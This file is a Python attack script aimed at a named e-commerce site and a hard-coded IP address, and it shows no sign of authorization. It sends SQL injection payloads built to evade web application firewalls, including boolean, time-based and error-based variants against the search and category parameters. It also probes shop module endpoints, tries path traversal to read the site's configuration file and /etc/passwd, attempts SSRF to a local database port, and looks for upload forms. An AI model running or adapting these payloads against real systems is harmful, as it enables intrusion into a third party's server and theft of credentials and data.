#!/usr/bin/env python3
import sys, json, time, ssl, socket, re, os
from urllib.parse import quote
IP='57.128.124.17'; PROD='subsonic.com'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36'
ERR=re.compile(r'(SQLSTATE|You have an error|mysqli|SQL syntax|Fatal error|Uncaught|Doctrine|PDOException|Duplicate entry|doesn.t exist|XPATH syntax)',re.I)
def http(host,meth,path,body=None,hdrs=None,timeout=25,sni=None,port=443):
    sni=sni or host; t0=time.time()
    data=body.encode() if isinstance(body,str) else (body or b'')
    h={'Host':host,'User-Agent':UA,'Accept':'text/html,application/json,*/*','Accept-Encoding':'identity','Connection':'close'}
    if body is not None:
        h['Content-Type']='application/x-www-form-urlencoded'; h['Content-Length']=str(len(data))
    for k,v in (hdrs or {}).items(): h[k]=v
    req=('%s %s HTTP/1.1\r\n'%(meth,path))+''.join('%s: %s\r\n'%(k,v) for k,v in h.items())+'\r\n'
    code=-1; loc=''; txt=''; err=''
    try:
        sock=socket.create_connection((IP,port),timeout=timeout)
        ctx=ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
        ctx.set_alpn_protocols(['http/1.1'])
        s=ctx.wrap_socket(sock,server_hostname=sni); s.sendall(req.encode()+data)
        buf=b''
        while True:
            ch=s.recv(65536)
            if not ch: break
            buf+=ch
            if len(buf)>3000000: break
        s.close()
        head,_,rest=buf.partition(b'\r\n\r\n'); lines=head.decode('latin-1').split('\r\n')
        mm=re.match(r'HTTP/\d\.\d (\d+)',lines[0] if lines else ''); code=int(mm.group(1)) if mm else -1
        hl=('\n'.join(lines)).lower()
        for ln in lines[1:]:
            if ln.lower().startswith('location:'): loc=ln.split(':',1)[1].strip()
        if 'transfer-encoding: chunked' in hl:
            out=b''; p=rest
            while True:
                i=p.find(b'\r\n'); 
                if i<0: break
                try: n=int(p[:i].split(b';')[0],16)
                except: break
                if n==0: break
                out+=p[i+2:i+2+n]; p=p[i+2+n+2:]
            rest=out
        txt=rest.decode('utf-8','replace')
    except Exception as e: err=str(e)[:80]
    el=time.time()-t0
    marks=sorted(set(x.group(0)[:28] for x in ERR.finditer(txt)))[:5]
    prods=len(re.findall(r'js-product',txt))
    print(json.dumps({'m':meth,'p':path[:170],'code':code,'len':len(txt),'sec':round(el,2),'loc':loc[:80],'prods':prods,'marks':marks,'err':err}))
    return code,txt,el

BASE='https://subsonic.com'
def q(p): return quote(p,safe="'")

def sqljob():
    # baseline
    for s in ['gaming','gaming%ZA']:
        http(PROD,'GET','/fr/recherche?s='+quote(s,safe=''))
    # TRUE/FALSE pairs with WAF-evasion syntaxes
    pairs=[("gaming'AND(1)=1-- -","gaming'AND(1)=2-- -"),
           ("gaming'AND(1)LIKE(1)-- -","gaming'AND(1)LIKE(2)-- -"),
           ("gaming'&&(1)=1-- -","gaming'&&(1)=2-- -"),
           ("gaming'||(1)=1-- -","gaming'||(1)=2-- -"),
           ("gaming'%09AND%09(1)=1--%09-","gaming'%09AND%09(1)=2--%09-"),
           ("gaming'/**/AND/**/(1)=1-- -","gaming'/**/AND/**/(1)=2-- -"),
           ("gaming'AND/**/(1)=1-- -","gaming'AND/**/(1)=2-- -"),
           ("gaming'AND(1)IN(1)-- -","gaming'AND(1)IN(2)-- -")]
    for a,b in pairs:
        http(PROD,'GET','/fr/recherche?s='+quote(a,safe=''))
        http(PROD,'GET','/fr/recherche?s='+quote(b,safe=''))
    # time-based attempts
    for p in ["gaming'AND(SELECT(0)FROM(SELECT(SLEEP(4)))a)-- -",
              "gaming'AND(SELECT(SLEEP(4)))-- -",
              "gaming'AND GET_LOCK('x',4)-- -",
              "gaming'AND RLIKE(SELECT(SLEEP(4)))-- -"]:
        http(PROD,'GET','/fr/recherche?s='+quote(p,safe=''),timeout=40)
    # error-based, obfuscated
    for p in ["gaming'AND(EXTRACTVALUE(1,CONCAT(0x7e,version())))-- -",
              "gaming'AND/**/EXTRACTVALUE(1,CONCAT(0x7e,version()))-- -",
              "gaming'AND(UPDATEXML(1,CONCAT(0x7e,version()),1))-- -"]:
        http(PROD,'GET','/fr/recherche?s='+quote(p,safe=''))
    # second sink: product page facet with encoded name
    for p in ['gaming',"gaming'","gaming'AND(1)=1-- -","gaming'AND(1)=2-- -"]:
        http(PROD,'GET','/fr/7-chaises-gaming?%71='+quote(p,safe=''))

def modjob():
    # ajax endpoints via legacy front controller (index.php?fc=module) and direct
    t=[('GET','/modules/paypal/express_checkout/ajax.php?get_qty=1&id_product=171',None),
       ('GET','/index.php?fc=module&module=paypal&controller=express_checkout&get_qty=1&id_product=171',None),
       ('GET','/module/productcomments/CommentGrade?id_products[]=890',None),
       ('GET','/index.php?fc=module&module=productcomments&controller=commentgrade&id_products[]=890',None),
       ('GET','/index.php?fc=module&module=leocustomajax&controller=leoajax&rand=1',None),
       ('GET','/index.php?fc=module&module=sendtoafriend&controller=sendtoafriend_ajax&id_product=1',None),
       ('GET','/index.php?fc=module&module=phcompatlogos&controller=render&ajax=1&ids=890',None),
       ('POST','/index.php?fc=module&module=creativeelements&controller=ajax','action=get_widgets'),
       ('POST','/index.php?fc=module&module=psgdpr&controller=FrontAjaxGdpr','action=getData'),
       ('GET','/index.php?fc=module&module=lgconsultas&controller=responses&id=1',None),
       ('GET',"/index.php?fc=module&module=lgconsultas&controller=responses&id=1'",None)]
    for meth,p,b in t: http(PROD,meth,p,b)
    # traversal / LFI candidates
    for p in ['/download-file.php?filename=../../app/config/parameters.php',
              '/download-file.php?filename=../../../../etc/passwd',
              '/download-file.php?filename=/etc/passwd',
              '/download-file.php?filename=../../var/cache/prod/appParameters.php',
              '/download-file.php?filename=....//....//app/config/parameters.php',
              '/download-file.php?filename=..%2f..%2fapp%2fconfig%2fparameters.php',
              '/index.php?controller=download-file&filename=../../app/config/parameters.php',
              '/modules/productcomments/../../app/config/parameters.php',
              '/fr/module/productcomments/../../app/config/parameters.php']:
        http(PROD,'GET',p)
    # SSRF
    for p in ['/modules/mondialrelay/ajax.php?url=http://127.0.0.1:3306/',
              '/modules/upsell/ajax.php?url=http://127.0.0.1:3306/',
              '/index.php?fc=module&module=mondialrelay&controller=ajax&url=http://127.0.0.1:3306/',
              '/fr/module/blockwishlist/mywishlist']:
        http(PROD,'GET',p)
    # upload/form recon on product page & contact
    for p in ['/fr/7-chaises-gaming','/fr/nous-contacter','/fr/inscription']:
        c,t,_=http(PROD,'GET',p)
        feats={k:t.lower().count(k) for k in ['enctype="multipart','type="file"','customization','upload','id_product_attribute']}
        print(json.dumps({'page':p,'code':c,'feats':feats}))

M=sys.argv[1] if len(sys.argv)>1 else 'sql'
(sqljob if M=='sql' else modjob)()
print('=== END',M,'===')
